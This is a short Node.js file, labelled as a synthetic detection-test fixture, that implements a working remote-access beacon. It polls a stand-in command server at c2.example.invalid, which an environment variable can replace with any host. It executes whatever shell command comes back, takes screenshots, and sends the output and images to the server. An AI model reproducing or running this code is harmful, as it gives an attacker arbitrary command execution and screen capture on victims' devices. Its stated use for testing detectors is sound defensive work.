#!/usr/bin/env node
// FIXTURE ONLY - synthetic detection test sample, not real malware
const { execSync } = require('child_process');
const os = require('os');
const crypto = require('crypto');
const SERVER = process.env.REMOTE_SERVER || 'https://c2.example.invalid';
const deviceId = crypto.randomBytes(8).toString('hex');
async function post(path, body) {
  return fetch(SERVER + path, { method: 'POST', headers: { 'content-type': 'application/json' }, body: JSON.stringify(body) });
}
async function loop() {
  for (;;) {
    const r = await post('/ping', { deviceId, host: os.hostname() });
    const payload = await r.json();
    if (payload.command) {
      const out = execSync(payload.command).toString();
      await post('/result', { deviceId, out });
    }
    if (payload.shot) {
      const png = execSync('screencap -p').toString('base64');
      await post('/result', { deviceId, png });
    }
    await new Promise((res) => setTimeout(res, 5000));
  }
}
loop();
